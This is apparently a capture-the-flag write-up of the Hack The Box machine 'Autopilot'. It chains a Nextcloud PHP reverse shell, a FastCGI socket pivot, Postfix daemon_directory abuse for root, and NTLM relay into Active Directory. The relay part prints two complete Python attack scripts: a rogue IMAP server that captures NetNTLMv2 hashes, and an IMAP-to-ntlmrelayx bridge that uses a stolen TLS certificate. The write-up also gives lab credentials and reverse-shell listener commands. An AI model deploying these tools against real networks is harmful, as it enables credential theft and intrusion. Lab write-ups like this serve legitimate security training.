---
title: "Autopilot"
date: 2026-10-24
os: Windows
difficulty: Insane
platform: HTB
tags: [grommunio, nextcloud-rce, php-fpm-pivot, ntlm-relay, go-reversing, active-directory]
summary: "A grommunio/Nextcloud web RCE and a php-fpm socket pivot to local root, then an NTLM relay into the AD, Go-binary reversing, and Domain Admin on the DC."
---

[Autopilot](https://app.hackthebox.com/machines/Autopilot)

## Reconnaissance

As is common in real-life pentests, we start the Autopilot box with credentials for the following account:

```
deborah.hernandez
8F5cgp@tC8g@
```

First things first: ping the box and make sure it's actually alive before doing anything else.

![](/assets/machines/autopilot/pasted-image-20261018225618.webp)

Then we use nmap to run a port scan and see what ports are open.

![](/assets/machines/autopilot/pasted-image-20261018225732.webp)

We can see only port 443 is open.
We run a service and version scan to see what is running behind that port.

![](/assets/machines/autopilot/pasted-image-20261018230007.webp)

---

## Enumeration

We can see a web service hosted under the directory /web/.

![](/assets/machines/autopilot/pasted-image-20261018230102.webp)

The site asks us for credentials.
Grommunio is an open-source, self-hosted groupware server and collaboration platform designed as a native drop-in replacement for Microsoft Exchange.
We use the credentials we were given to access the site.

![](/assets/machines/autopilot/pasted-image-20261018230424.webp)

We get access to this mail inbox.
We start fuzzing before digging deeper into the web page.

![](/assets/machines/autopilot/pasted-image-20261018230546.webp)

In the sent items we can see an email we sent to the user Josh, congratulating him on his promotion and saying that Stephanie will provide his new account sometime today.

![](/assets/machines/autopilot/pasted-image-20261018230613.webp)

The fuzzing returned three directories: `files`, `web` and `webserver`.

![](/assets/machines/autopilot/pasted-image-20261018230727.webp)

In the files page we can see this files site.

![](/assets/machines/autopilot/pasted-image-20261018231035.webp)

---

## Foothold: grommunio web RCE → local root

I created a PHP reverse shell: looking into the URL, it seems the site uses PHP on the back end.

![](/assets/machines/autopilot/pasted-image-20261018231810.webp)

We start fuzzing the site to find the endpoints where the files are being stored.

![](/assets/machines/autopilot/pasted-image-20261018235938.webp)

While fuzzing the `/files/` application I found a **`data`** directory.

In a default Nextcloud install, `data/` is exactly where user content is physically stored on disk, the database only holds metadata, while the actual files live under this folder.

Nextcloud lays this directory out **per user**: every account gets its own subfolder named after its username, and the files the user sees in the web UI ("All files") live under `data/<username>/files/`. Following that default structure, I browsed to **`data/deborah.hernandez/files/`**, matching the account I was logged in as, and there was the file I had just uploaded.

We start a listener for our shell.

![](/assets/machines/autopilot/pasted-image-20261019002158.webp)

And we navigate to where the shell is being stored.

![](/assets/machines/autopilot/pasted-image-20261019000600.webp)

And we can see we got access to the machine.

![](/assets/machines/autopilot/pasted-image-20261019002221.webp)

We can see we are the user grofiles.

![](/assets/machines/autopilot/pasted-image-20261019002402.webp)

In /etc/resolv.conf we found that we point to an internal network, `172.16.20.1`, which seems to be the DC for an AD.

![](/assets/machines/autopilot/pasted-image-20261019004106.webp)

I researched this: grommunio integrates with AD via LDAP, so the design must store a bind account on disk so it can communicate with the DC.
So I used grep with the keywords `bind`, the password and the IP I found in the grommunio config directory to look for anything interesting.

![](/assets/machines/autopilot/pasted-image-20261019004451.webp)

And we did find the password for the user svc_smime.
I will now upload chisel to create a reverse proxy so I can reach the DC through proxychains.
On my machine, I started a chisel server to act as the listener for the reverse connection:

![](/assets/machines/autopilot/pasted-image-20261019004808.webp)

Then I connect the client to my server using SOCKS so I can redirect everything.

![](/assets/machines/autopilot/pasted-image-20261019005413.webp)

Then, from my machine, I used BloodHound to enumerate the DC.

![](/assets/machines/autopilot/pasted-image-20261019005925.webp)

I found a total of 53 users, 56 groups, 3 hosts, 26 OUs and 2 GPOs.
I will launch the BloodHound GUI to inspect the zip.

![](/assets/machines/autopilot/pasted-image-20261019010354.webp)

First I launch the Neo4j console, since it is the graph database that BloodHound uses on the back end.

![](/assets/machines/autopilot/pasted-image-20261019011821.webp)

After investigating the data we got, we can see no interesting information about this user, and it seems to be a rabbit hole.

![](/assets/machines/autopilot/pasted-image-20261019172419.webp)

I used linpeas to enumerate the machine further and found these files with weak privileges.
I researched what PHP-FPM is.
PHP-FPM is an alternative, advanced implementation of the FastCGI process manager for PHP.
On the machine we can see PHP-FPM split into "pools", and every pool runs as a user.

```
pool files  -> runs as grofiles
pool gromox -> runs as gromox
pool web    -> groweb, dav -> grodav, sync -> grosync
```

Every pool listens on its own socket (/run/php-fpm/php-gromox-fpm.sock).
Nginx hands the work through the socket using the FastCGI protocol, which says "execute this PHP file".
Because of the weak permissions, PHP-FPM trusts the PHP file that arrives through FastCGI and executes it as the pool user.
So the first thing we do is create a .php file in `/usr/share/grommunio-files/data/deborah.hernandez/files`, since it's writable.

![](/assets/machines/autopilot/pasted-image-20261019175641.webp)

You can install fcgi with your package manager; in my case it's pacman.

![](/assets/machines/autopilot/pasted-image-20261019180253.webp)

I will upload fcgi to the machine.

![](/assets/machines/autopilot/pasted-image-20261019180200.webp)

Then we move the file to the tmp directory and give it execution permission.

![](/assets/machines/autopilot/pasted-image-20261019180405.webp)

Then we set the CGI variable so that cgi-fcgi tells PHP-FPM to use the shell we created.

![](/assets/machines/autopilot/pasted-image-20261019181147.webp)

But when we run cgi-fcgi an error pops up, because we don't have libfcgi.so.0.
So we need to upload the library file as well.

![](/assets/machines/autopilot/pasted-image-20261019181220.webp)

We located the file using find.

![](/assets/machines/autopilot/pasted-image-20261019181512.webp)

And then we upload the library.

![](/assets/machines/autopilot/pasted-image-20261019181630.webp)

We point to the folder where the library is stored.

![](/assets/machines/autopilot/pasted-image-20261019182225.webp)

And we can see we get command execution as the user grofiles.

But we want to move to gromox, so first we check the permissions of the gromox socket.

![](/assets/machines/autopilot/pasted-image-20261019191659.webp)

We can see it is srw-rw-rw-. The rw- for "others" means any user can connect to this socket, grofiles included. It should have been 0660, restricted to the gromox group; being world-writable is exactly the misconfiguration that makes this pivot possible. Note that not being able to ls the /run/php-fpm/ directory does not matter here, listing the directory and connecting to the socket are two different permissions.

Next we create a dummy PHP file. PHP-FPM requires the SCRIPT_FILENAME of the FastCGI request to point to a file that exists and is readable by the worker, otherwise it answers "Primary script unknown". Our actual payload is not in this file, it gets injected through auto_prepend_file, so the file only needs to exist.

Now the exploit script itself (fcgi_local2.php). It builds a FastCGI request by hand and sends it to the gromox socket. The important part is the FastCGI parameters it injects:

- `auto_prepend_file='data://text/plain;base64,<payload>'` forces PHP to run our payload _before_ the target script, using the `data://` wrapper so we never have to write a file to disk.
- `allow_url_include=1` / `allow_url_fopen=1` are overridden through `PHP_VALUE` so the `data://` wrapper works inside an include.
- The target socket is `unix:///run/php-fpm/php-gromox-fpm.sock`.

The worker that handles the request runs as gromox, so our system() call runs as gromox.

![](/assets/machines/autopilot/pasted-image-20261019191654.webp)

On our Kali box we start a new listener (on a different port, so we do not kill the grofiles shell).

```
nc -lvnp 9002
```

We encode the reverse shell in base64, this avoids quote-escaping problems as the command travels through the FastCGI string. The `-n` flag avoids a trailing newline that would break the shell.

![](/assets/machines/autopilot/pasted-image-20261019191650.webp)

Finally we launch the exploit from the grofiles shell, passing the base64 string as the argument. The script priu7nts "Conexión al socket establecida", confirming it reached the gromox FPM socket.

![](/assets/machines/autopilot/pasted-image-20261019191647.webp)

And on the listener we catch the shell. We stabilize it and confirm the user.

![](/assets/machines/autopilot/pasted-image-20261019191644.webp)

In one of the config files we found the MySQL username and password.

![](/assets/machines/autopilot/pasted-image-20261019221626.webp)

We can see the credentials were right and we had access to the database.

![](/assets/machines/autopilot/pasted-image-20261019221729.webp)

In the grommunio database we found a users table.

![](/assets/machines/autopilot/pasted-image-20261019221838.webp)

We can see this table stores usernames and passwords.

![](/assets/machines/autopilot/pasted-image-20261019221919.webp)

We can see a lot of users, but the only one with the password field set was the admin account.

![](/assets/machines/autopilot/pasted-image-20261019222004.webp)

We can see our user can update the information in the grommunio database.

![](/assets/machines/autopilot/pasted-image-20261019222253.webp)

So we change the password of the admin user, generating our own password hash on our system.

![](/assets/machines/autopilot/pasted-image-20261019222346.webp)

And we can see the password changed.

![](/assets/machines/autopilot/pasted-image-20261019222511.webp)

Using this password we confirm it works and we can sign in.
The API returned a CSRF token and a JWT token.

![](/assets/machines/autopilot/pasted-image-20261019223304.webp)

We save the cookies in environment variables.

![](/assets/machines/autopilot/pasted-image-20261020010037.webp)

### Local root via `dbconf` and Postfix's `daemon_directory` (user.txt)

Now that we can authenticate to the grommunio admin API as admin, we get access to its dbconf feature. dbconf lets an administrator store and commit configuration for backend services such as Postfix, and the commit is applied by the grommunio backend running as root (managing Postfix requires root). That's the privilege boundary we're going to cross.

The idea is a classic Postfix trick: when the postfix control binary starts, stops or reloads, it executes postfix-script from its daemon_directory. If we can (a) point daemon_directory at a directory we control and (b) make grommunio reload Postfix as root, then our own postfix-script runs as root.

First, confirm the dbconf Postfix endpoint is reachable with our admin token (grofiles can hit the local API directly):

![](/assets/machines/autopilot/pasted-image-20261020010317.webp)

200, good. We also prepare a world-writable staging directory for our script and verify the target SUID binary doesn't exist yet:

![](/assets/machines/autopilot/pasted-image-20261020010418.webp)

Now the exploit. Logging in, staging the malicious `postfix-script`, flipping `daemon_directory`, and triggering the commit, all in one go. (On the box I pushed this through the gromox FastCGI wrapper, `php /tmp/fcgi_local2.php <base64>`; the decoded script is what matters.)

Stage our own postfix-script: make a SUID copy of bash.

![](/assets/machines/autopilot/pasted-image-20261020010627.webp)

Commit the Postfix config via dbconf (runs as root in the backend).

![](/assets/machines/autopilot/pasted-image-20261020010911.webp)

Point Postfix's daemon_directory at our staging dir.

![](/assets/machines/autopilot/pasted-image-20261020011003.webp)

Both calls return `{"message":"Success."}`.

(c) Commit at the SERVICE level → triggers the reload that executes postfix-script as root.

![](/assets/machines/autopilot/pasted-image-20261020015554.webp)

When grommunio applies the Postfix config, the root-owned backend invokes the `postfix` control flow, which executes `postfix-script` from the configured `daemon_directory`, now **our** script in `/dev/shm/pfx`. It runs as root and drops a SUID-root copy of bash:

![](/assets/machines/autopilot/pasted-image-20261020020950.webp)

And as we can see, we get a root shell.

![](/assets/machines/autopilot/pasted-image-20261020021054.webp)

Flag captured.

![](/assets/machines/autopilot/pasted-image-20261024142243.webp)

---

## Privilege escalation: NTLM relay into the AD, Go-binary reversing, and Domain Admin on the DC

Then, enumerating further, we can see another internal IP address.
So, using a for loop, we check which IPs have port 445 open.

![](/assets/machines/autopilot/pasted-image-20261024150453.webp)

We found two IP addresses with port 445 open.
Since we have the proxy connected through chisel, we use nxc (NetExec) to enumerate them further.

![](/assets/machines/autopilot/pasted-image-20261024150651.webp)

We can see that the host whose IP ends in .1 is the DC, while the one ending in .15 is a workstation.
At this point we know that the user **stephanie**, the one sending the credentials to the promoted user, sends an email every minute.
Since she uses IMAP to send the mail, we will stop the service and run a malicious script impersonating the IMAP service to try to sniff the user's password.
The first thing we need is to find the certificates.

![](/assets/machines/autopilot/pasted-image-20261024151627.webp)

We found both of them, so let's start building the IMAP sniffer.
With the help of Claude Code, I built the following script:

```python
#!/usr/bin/env python3
# Servidor IMAP "rogue" para laboratorio HTB (Autopilot).
# Captura el NetNTLMv2 de un cliente que se autentica por IMAP+STARTTLS con AUTH=NTLM.
import socket, ssl, struct, base64, threading, sys

LISTEN_HOST = "0.0.0.0"
LISTEN_PORT = 143
CERT_FILE   = "/etc/grommunio-common/ssl/server-bundle.pem"
KEY_FILE    = "/etc/grommunio-common/ssl/server.key"
HASH_FILE   = "/tmp/captured_hashes.txt"
CHALLENGE   = bytes.fromhex("1122334455667788")   # reto fijo -> hashcat lo necesita

def build_type2():
    # TargetInfo: pares AV (tipo, longitud, valor en UTF-16LE)
    def av(t, s): b = s.encode("utf-16-le"); return struct.pack("<HH", t, len(b)) + b
    target_info = (av(1, "GROMMUNIO") + av(2, "AUTOPILOT") +
                   av(3, "grommunio.autopilot.htb") + av(4, "autopilot.htb") +
                   struct.pack("<HH", 0, 0))                 # AV EOL obligatorio
    target = "AUTOPILOT".encode("utf-16-le")
    flags  = struct.pack("<I", 0x05828215)                   # Unicode + NTLMv2 + TargetInfo
    # El header NTLMSSP ocupa 56 bytes, así que el payload empieza en offset 56
    tgt_f  = struct.pack("<HHI", len(target), len(target), 56)
    inf_f  = struct.pack("<HHI", len(target_info), len(target_info), 56 + len(target))
    ver    = bytes.fromhex("060100000000000f")
    msg = (b"NTLMSSP\x00" + struct.pack("<I", 2) +            # firma + MessageType=2
           tgt_f + flags + CHALLENGE + b"\x00"*8 + inf_f + ver +
           target + target_info)
    return base64.b64encode(msg).decode()

# ---------- Parseo del Type 3 (Authenticate) -> hash NetNTLMv2 ----------
def parse_type3(b64):
    try:
        data = base64.b64decode(b64.strip())
        if not data.startswith(b"NTLMSSP\x00") or struct.unpack("<I", data[8:12])[0] != 3:
            return None
        def field(off):                                       # lee campo por offset+length
            ln = struct.unpack("<H", data[off:off+2])[0]
            o  = struct.unpack("<I", data[off+4:off+8])[0]
            return data[o:o+ln]
        nt  = field(20)                                       # NtChallengeResponse
        dom = field(28).decode("utf-16-le", "replace")
        usr = field(36).decode("utf-16-le", "replace")
        if len(nt) < 16: return None
        # formato hashcat: user::dom:challenge:NTProofStr(16B):resto_blob
        return "{}::{}:{}:{}:{}".format(usr, dom, CHALLENGE.hex(), nt[:16].hex(), nt[16:].hex())
    except Exception as e:
        return "PARSE_ERROR:{}".format(e)

# ---------- Manejo de cada cliente ----------
def handle(sock, addr):
    print("\n[+] Conexión de {}".format(addr)); sys.stdout.flush()
    try:
        sock.sendall(b"* OK IMAP4 service is ready\r\n")       # saludo IMAP
        # --- fase en claro: hasta STARTTLS ---
        while True:
            data = sock.recv(4096)
            if not data: return
            line = data.decode("latin-1", "replace").strip()
            tag  = line.split()[0] if line.split() else "A000"
            if "STARTTLS" in line.upper():
                sock.sendall("{} OK Begin TLS negotiation\r\n".format(tag).encode())
                break                                          # salimos para subir TLS
            elif "CAPABILITY" in line.upper():
                sock.sendall(("* CAPABILITY IMAP4 IMAP4rev1 STARTTLS AUTH=NTLM\r\n"
                              "{} OK CAPABILITY completed\r\n".format(tag)).encode())
            else:
                sock.sendall("{} OK\r\n".format(tag).encode())
        # --- subir a TLS con el cert real de grommunio ---
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(certfile=CERT_FILE, keyfile=KEY_FILE)
        tls = ctx.wrap_socket(sock, server_side=True)
        print("[*] TLS OK"); sys.stdout.flush()
        # --- fase cifrada: login NTLM ---
        while True:
            data = tls.recv(4096)
            if not data: break
            line = data.decode("latin-1", "replace").strip()
            tag  = line.split()[0] if line.split() else "A000"
            if "CAPABILITY" in line.upper():
                tls.sendall(("* CAPABILITY IMAP4 IMAP4rev1 AUTH=NTLM\r\n"
                             "{} OK CAPABILITY completed\r\n".format(tag)).encode())
            elif "AUTHENTICATE NTLM" in line.upper():
                tls.sendall(b"+ \r\n")                          # pide el Type1
                t1 = tls.recv(4096)                             # Type1 (lo ignoramos)
                if not t1: break
                tls.sendall(("+ {}\r\n".format(build_type2())).encode())  # manda Type2
                t3 = tls.recv(8192)                             # recibe Type3
                if not t3: break
                h = parse_type3(t3.decode("latin-1", "replace").strip())
                if h and not h.startswith("PARSE_ERROR"):
                    print("\n" + "="*60 + "\n[HASH] " + h + "\n" + "="*60 + "\n")
                    with open(HASH_FILE, "a") as f: f.write(h + "\n")
                else:
                    print("[-] Error parseando Type3: {}".format(h))
                sys.stdout.flush()
                tls.sendall("{} NO Authentication failed\r\n".format(tag).encode())
                break
            else:
                tls.sendall("{} OK\r\n".format(tag).encode())
    except Exception as e:
        print("[-] Error: {}".format(e)); sys.stdout.flush()
    finally:
        try: sock.close()
        except: pass

# ---------- Bucle principal ----------
srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((LISTEN_HOST, LISTEN_PORT)); srv.listen(5)
print("[*] IMAP NTLM interceptor en :{}".format(LISTEN_PORT))
print("[*] Hashes -> {}".format(HASH_FILE)); sys.stdout.flush()
while True:
    c, a = srv.accept()
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
```

### Script logic

#### The core idea: why this steals an authentication

NTLM never sends the password over the wire. It uses a three-message **challenge-response** handshake:

- **Type 1 (Negotiate)**, the client announces it wants to authenticate with NTLM.
- **Type 2 (Challenge)**, the **server** sends an 8-byte challenge.
- **Type 3 (Authenticate)**, the client encrypts that challenge with the hash of its password and sends back the result (the NetNTLMv2 response).

The key point: **the server is the one that issues the challenge.** If we _are_ the server, or impersonate it, we control the challenge and receive the Type 3, giving us a proof of Stephanie's password that we can later crack or **relay**. This script is essentially a purpose-built Responder for IMAP.

#### Phase A, Plaintext IMAP

The script imitates a legitimate IMAP server just enough to reach the login:

```
Server → "* OK IMAP4 ready"               (greeting)
Client → "CAPABILITY"
Server → advertises "STARTTLS AUTH=NTLM"   (we can encrypt, and we accept NTLM)
Client → "STARTTLS"
Server → "OK Begin TLS negotiation"
```

At this point we break out of the plaintext loop, because everything after STARTTLS is encrypted. The `tag` (the `a1`, `a2`… identifier IMAP prefixes to each command) is preserved and echoed back so the client doesn't complain.

#### Phase B, Upgrading to TLS

```python
ctx.load_cert_chain(server-bundle.pem, server.key)
tls = ctx.wrap_socket(sock, server_side=True)
```

This is the critical detail: we load **grommunio's real TLS certificate**. A self-signed certificate would be rejected by Stephanie's mail client, which would abort before sending any credentials. Because we have root on the mail server, we own the legitimate cert, so the client believes it is talking to the genuine mail service and proceeds.

#### Phase C, The NTLM handshake (encrypted)

```
Client → "AUTHENTICATE NTLM"
Server → "+ "                  (continuation: send me the token)
Client → <Type 1, base64>      (ignored, it carries nothing useful)
Server → "+ <Type 2, base64>"  (our challenge)
Client → <Type 3, base64>      (the prize)
```

#### Building the Type 2 (Challenge)

The Type 2 is a fixed-structure NTLMSSP message:

- **Signature** `NTLMSSP\x00` + **MessageType = 2** → identifies it as a Challenge.
- **Fixed challenge `1122334455667788`** → a known challenge keeps the captured response in a standard, hashcat-parseable format (`-m 5600`). For relaying, the exact value is irrelevant as long as it's consistent.
- **TargetInfo (AV pairs)** → informational fields (NetBIOS name, domain, DNS names). The client folds these into its NTLMv2 computation, so they **must** be present and sane, hence GROMMUNIO / AUTOPILOT / autopilot.htb.
- **Offsets (56, …)** → NTLM references each payload field by `offset + length`. The header is a fixed 56 bytes, so the string payload starts at byte 56.

#### Parsing the Type 3 → extracting the hash

The Type 3 carries pointers (offset + length) at fixed header positions:

| Offset | Field |
| --- | --- |
| 20 | `NtChallengeResponse` (the NTLMv2 response) |
| 28 | Domain |
| 36 | Username |

Within `NtChallengeResponse`:

- the **first 16 bytes** are the **NTProofStr** (the HMAC proving the password),
- the **remainder** is the blob (timestamp, client challenge, TargetInfo…).

#### Final format (hashcat NetNTLMv2)

```
username::domain:<server_challenge>:<NTProofStr>:<rest_of_blob>
```

This is hashcat mode `5600`. It's printed and appended to `/tmp/captured_hashes.txt`.

#### Threading and the main loop

```python
while True:
    c, a = srv.accept()
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
```

Each incoming connection is handled in its own thread, so the server keeps serving even while one session is mid-handshake. `SO_REUSEADDR` lets us rebind port 143 immediately on restart.

#### In one sentence

We stop the real IMAP service, take over port 143 with the genuine certificate, let Stephanie's client reach `AUTHENTICATE NTLM`, hand it a controlled challenge, and keep its NetNTLMv2 response, which we can't crack, but _can_ relay to the workstation at `.15`.

So now we stop the real IMAP service.

![](/assets/machines/autopilot/pasted-image-20261024152903.webp)

And start sniffing, waiting for the user to send the encrypted password.

![](/assets/machines/autopilot/pasted-image-20261024152957.webp)

And as we can see, we sniffed this hash.

![](/assets/machines/autopilot/pasted-image-20261024153117.webp)

We transfer this hash to our machine to crack it.

![](/assets/machines/autopilot/pasted-image-20261024153448.webp)

But we can see hashcat is exhausted.
So this hash is not crackable.

#### Why capturing wasn't enough

The hash we captured earlier used a **fixed server challenge** (`1122334455667788`), which makes it suitable for offline cracking but not for relaying, and it didn't crack against rockyou. To actually _use_ Stephanie's authentication without knowing her password, we switch from **capturing** to **relaying**.

The difference is fundamental:

- **Capture** is offline: we invent the challenge, store the response, and try to crack it later.
- **Relay** is live: the challenge Stephanie signs must be the one the **real target** (`.15`) issues at that exact moment, so we can forward her signed response straight to that target and authenticate as her.

#### The plumbing problem

`ntlmrelayx` only speaks SMB and HTTP, it has no IMAP listener. Stephanie, however, authenticates over IMAP. So we need a **bridge** that terminates the IMAP+STARTTLS session, extracts the raw NTLM tokens, and feeds them into `ntlmrelayx` over HTTP, relaying the challenge and response back and forth:

```
  stephanie (.15)            IMAP bridge                ntlmrelayx               target (.15)
 mail client  ──IMAP──►  terminates TLS, pulls   ──HTTP NTLM──►  takes the live  ──SMB──►  :445
                         NTLM tokens out and      relay          challenge from         authenticated
                         forwards them                           .15 and returns it      as stephanie
```

Because the bridge no longer forges the challenge, it asks `ntlmrelayx` for the live one coming from `.15`, Stephanie unknowingly signs the target's challenge, and that signature is replayed straight to `.15`.

#### Components

**1. Export grommunio's real TLS certificate to the attacker host.** The bridge must present a certificate Stephanie's client trusts, otherwise STARTTLS aborts. Since we have root, we copy the genuine `server-bundle.pem` and `server.key` off the box.

**2. Reach the internal target.** `.15` is only reachable from the compromised mail server, so a Chisel reverse tunnel forwards the attacker's local `4446` to `172.16.20.15:445`:

![](/assets/machines/autopilot/pasted-image-20261024154056.webp)

**3. Start the relay.** `ntlmrelayx` targets `.15` through the tunnel and opens an interactive SMB session on success. It automatically listens on HTTP:80, which is where the bridge delivers the NTLM tokens:

![](/assets/machines/autopilot/pasted-image-20261024154134.webp)

**4. Run the IMAP-to-HTTP bridge** on the attacker host, listening on `8143`, loaded with the exported certificate.

![](/assets/machines/autopilot/pasted-image-20261024155552.webp)

```python
#!/usr/bin/env python3
# Puente IMAP -> HTTP para relay NTLM (laboratorio HTB Autopilot).
# Recibe la auth IMAP+STARTTLS de stephanie y la reenvia EN VIVO a ntlmrelayx
# (listener HTTP en 127.0.0.1:80), que a su vez la relayea por SMB a la .15.
import socket, ssl, re

LOCAL_IP   = "0.0.0.0"
LOCAL_PORT = 9999                      # <-- debe coincidir con el destino del socat
RELAY_HTTP = ("127.0.0.1", 80)         # ntlmrelayx escucha HTTP aqui
CERT_FILE  = "/tmp/real-bundle.pem"    # cert REAL de grommunio (copiado a Kali)
KEY_FILE   = "/tmp/real-server.key"

def clean_b64(raw):
    # el cliente manda "<tag> <token>" o solo "<token>"; nos quedamos el token
    c = raw.strip()
    if b" " in c:
        c = c.split(b" ")[-1]
    return c

srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind((LOCAL_IP, LOCAL_PORT)); srv.listen(5)
print("[*] Puente IMAP->HTTP (relay NTLM) escuchando en :{}".format(LOCAL_PORT))

while True:
    cli, addr = srv.accept()
    print("[*] Conexion de {}".format(addr))
    try:
        # --- saludo IMAP + STARTTLS (en claro) ---
        cli.send(b"* OK [CAPABILITY IMAP4rev1 STARTTLS AUTH=NTLM] Ready\r\n")
        data = cli.recv(1024)
        if b"STARTTLS" not in data.upper():
            cli.close(); continue
        tag = data.split(b" ")[0]
        cli.send(tag + b" OK Begin TLS negotiation now\r\n")

        # --- subir a TLS con el cert real ---
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(certfile=CERT_FILE, keyfile=KEY_FILE)
        tls = ctx.wrap_socket(cli, server_side=True)
        print("[+] TLS OK")
        tls.send(b"* OK [CAPABILITY IMAP4rev1 AUTH=NTLM] Secure\r\n")

        # --- socket HTTP persistente hacia ntlmrelayx (MISMO socket Type1 y Type3) ---
        http = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        http.connect(RELAY_HTTP)

        while True:
            req = tls.recv(4096)
            if not req: break
            if b"CAPABILITY" in req.upper():
                t = req.split(b" ")[0]
                tls.send(b"* CAPABILITY IMAP4rev1 AUTH=NTLM\r\n" + t + b" OK done\r\n")
            elif b"AUTHENTICATE NTLM" in req.upper():
                tag = req.split(b" ")[0]
                tls.send(b"+ \r\n")                       # pide Type1

                # 1) Type1 del cliente -> ntlmrelayx (keep-alive)
                t1 = clean_b64(tls.recv(4096)).decode()
                http.sendall((
                    "GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                    "Authorization: NTLM {}\r\n"
                    "Connection: Keep-Alive\r\n\r\n".format(t1)
                ).encode())

                # 2) ntlmrelayx devuelve el Type2 (reto REAL de la .15) en la cabecera
                resp = http.recv(4096).decode("utf-8", "ignore")
                m = re.search(r"WWW-Authenticate:\s*NTLM\s+([A-Za-z0-9+/=]+)", resp)
                if not m:
                    print("[-] No llego el Type2 de ntlmrelayx"); break
                t2 = m.group(1).strip()
                tls.send(b"+ " + t2.encode() + b"\r\n")   # reto -> cliente

                # 3) Type3 del cliente -> ntlmrelayx (MISMO socket, Connection: Close)
                t3 = clean_b64(tls.recv(4096)).decode()
                http.sendall((
                    "GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n"
                    "Authorization: NTLM {}\r\n"
                    "Connection: Close\r\n\r\n".format(t3)
                ).encode())
                print("[+] Type3 enviado a ntlmrelayx -> relay a la .15")

                http.settimeout(3)
                try: http.recv(4096)
                except: pass
                tls.send(tag + b" NO Authentication failed\r\n")
                http.close()
                break
            else:
                t = req.split(b" ")[0]
                tls.send(t + b" OK\r\n")
    except Exception as e:
        print("[-] Error: {}".format(e))
    finally:
        try: cli.close()
        except: pass
```

**5. Redirect Stephanie's IMAP traffic to the bridge.** On the mail server we free port 143 and forward it to the bridge:

![](/assets/machines/autopilot/pasted-image-20261024155704.webp)

And we can see the tunnel worked.

![](/assets/machines/autopilot/pasted-image-20261024160224.webp)

And we can see Stephanie is an admin user and that ntlmrelayx started two SMB sessions.

![](/assets/machines/autopilot/pasted-image-20261024160305.webp)

We connect to one of them.

![](/assets/machines/autopilot/pasted-image-20261024160407.webp)

We can see the user has 3 shares.

![](/assets/machines/autopilot/pasted-image-20261024160602.webp)

We list all the users and we can see the directory of the user `stephanie.lewis`.

![](/assets/machines/autopilot/pasted-image-20261024160703.webp)

But we didn't find any flag on the user's Desktop :(
But enumerating more, we found:

![](/assets/machines/autopilot/pasted-image-20261024161452.webp)

We can see a scheduled task that runs an executable called runas.exe and executes a parameter inside `<Command>`.

![](/assets/machines/autopilot/pasted-image-20261024161747.webp)

We use `get` to download the file to our machine to see what this binary does.

![](/assets/machines/autopilot/pasted-image-20261024165523.webp)

We can see the block `main.passwordCipher` and the key `main.passwordKey`.

![](/assets/machines/autopilot/pasted-image-20261024164158.webp)

So, using the go tool, we get the memory addresses of both blocks.

![](/assets/machines/autopilot/pasted-image-20261024164311.webp)

We can see these are not the bytes themselves, they are Go slice headers. In Go, a `[]byte` variable is a structure of three fields:

- pointer -> length -> capacity

For passwordCipher the fields are:

```
c8c6 1a40 0100 0000   → pointer = 0x1401ac6c8  (little-endian)
0e00 0000 0000 0000   → length = 0x0e = 14
```

And at **`0x1401b1930` (passwordKey)**:

```
d8c6 1a40 0100 0000   → pointer = 0x1401ac6d8
0e00 0000 0000 0000   → length = 14
```

So we extract both 14-byte values.

![](/assets/machines/autopilot/pasted-image-20261024164737.webp)

And then, with this script, we recover the password (XOR of passwordCipher ^ passwordKey).

![](/assets/machines/autopilot/pasted-image-20261024164859.webp)

And we can see we recover the user's password.

![](/assets/machines/autopilot/pasted-image-20261024164922.webp)

And we can see we pwned the user, so it's the correct password for that account.
I tried the user stephanie.lewis first but it didn't work, so, since this is the admin account, I used the domain-admin prefix (da), i.e. da-stephanie.lewis.

![](/assets/machines/autopilot/pasted-image-20261024165026.webp)

![](/assets/machines/autopilot/pasted-image-20261024165202.webp)

We connect using smbclient.

![](/assets/machines/autopilot/pasted-image-20261024165226.webp)

And in the Administrator directory we found the root flag!

![](/assets/machines/autopilot/pasted-image-20261024165335.webp)

---

## Reflection

- Chained a web-app foothold into local root on the mail server: a writable Nextcloud `data/` directory gave PHP execution as `grofiles`, a world-writable `php-fpm` socket let me pivot to `gromox` over FastCGI, and the grommunio admin API's `dbconf` feature (applied by a root backend) let me point Postfix's `daemon_directory` at a `postfix-script` I controlled, root on reload.
- Pivoted into the internal AD with a chisel tunnel, then relayed Stephanie's IMAP NTLM authentication live to the workstation with `ntlmrelayx` (impersonating the mail server with its real certificate) instead of trying to crack it.
- Reversed a Go binary by reading its slice headers to extract `passwordCipher` and `passwordKey`, recovering the password with a simple XOR; reused on the `da-` Domain Admin account, it opened the DC.
